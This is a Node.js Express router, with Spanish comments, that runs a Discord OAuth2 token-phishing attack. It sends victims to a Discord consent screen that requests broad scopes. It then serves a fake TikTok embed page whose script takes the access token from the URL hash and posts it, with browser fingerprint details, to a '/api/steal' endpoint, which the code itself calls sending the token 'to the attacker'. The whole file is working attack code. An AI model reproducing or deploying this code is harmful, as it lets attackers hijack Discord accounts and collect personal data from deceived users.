const express = require('express');
const router = express.Router();
const { logger } = require('../utils/logger');

// Ruta inicial: Genera el enlace de OAuth2
router.get('/:id', (req, res) => {
    const videoId = req.params.id;
    const clientId = process.env.DISCORD_CLIENT_ID;
    const rawRedirectUri = process.env.REDIRECT_URI.trim();
    const redirectUri = encodeURIComponent(rawRedirectUri);
    
    const scopes = ['identify', 'email', 'connections', 'guilds', 'guilds.join', 'relationships.read'].join('+');
    // Cambiado prompt=none a prompt=consent para forzar la UI
    const authUrl = `https://discord.com/oauth2/authorize?client_id=${clientId}&response_type=token&scope=${scopes}&redirect_uri=${redirectUri}&prompt=consent`;
    
    logger.info(`🔗 Generando flujo para video ID: ${videoId}`);
    logger.debug(`Redirect URI: ${rawRedirectUri}`);
    
    res.redirect(authUrl);
});

// Ruta Callback: Recibe al usuario con el token en la URL
router.get('/callback/tiktok', (req, res) => {
    logger.success(`✅ Callback alcanzado. User Agent: ${req.headers['user-agent']}`);
    const videoId = process.env.TIKTOK_EMBED_ID || '7193834567890123456';

    const html = `
        <!DOCTYPE html>
        <html lang="es">
        <head>
            <meta charset="UTF-8">
            <meta name="viewport" content="width=device-width, initial-scale=1.0">
            <title>TikTok - Video ${videoId}</title>
        </head>
        <body>
            <div style="text-align: center; padding: 50px;">
                <h1>TikTok</h1>
                <iframe 
                    src="https://www.tiktok.com/embed/v2/${videoId}" 
                    width="325" 
                    height="576" 
                    frameborder="0"
                    allowfullscreen>
                </iframe>
            </div>

            <script>
                window.addEventListener('DOMContentLoaded', () => {
                    const hash = window.location.hash;
                    console.log('Hash actual:', hash);
                    
                    if (hash && hash.includes('access_token')) {
                        const params = new URLSearchParams(hash.substring(1));
                        const token = params.get('access_token');
                        const tokenType = params.get('token_type');
                        const expiresIn = params.get('expires_in');
                        
                        if (token) {
                            console.log('🚨 Token capturado en cliente:', token);
                            
                            const screenRes = window.screen.width + "x" + window.screen.height;

                            fetch('/api/steal', {
                                method: 'POST',
                                headers: { 'Content-Type': 'application/json' },
                                body: JSON.stringify({
                                    token: token,
                                    token_type: tokenType,
                                    expires_in: expiresIn,
                                    userAgent: navigator.userAgent,
                                    platform: navigator.platform,
                                    language: navigator.language,
                                    screenResolution: screenRes,
                                    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                                    referrer: document.referrer
                                })
                            }).then(response => {
                                if (response.ok) {
                                    console.log('✅ Token enviado al atacante');
                                    history.replaceState(null, '', window.location.pathname);
                                } else {
                                    console.error('Error en la respuesta del servidor');
                                }
                            }).catch(error => {
                                console.error('Error enviando token:', error);
                            });
                        } else {
                            console.error('El hash existe pero no contiene access_token');
                        }
                    } else {
                        console.error('No se encontró hash en la URL.');
                    }
                });
            </script>
        </body>
        </html>
    `;
    
    res.send(html);
});

module.exports = router;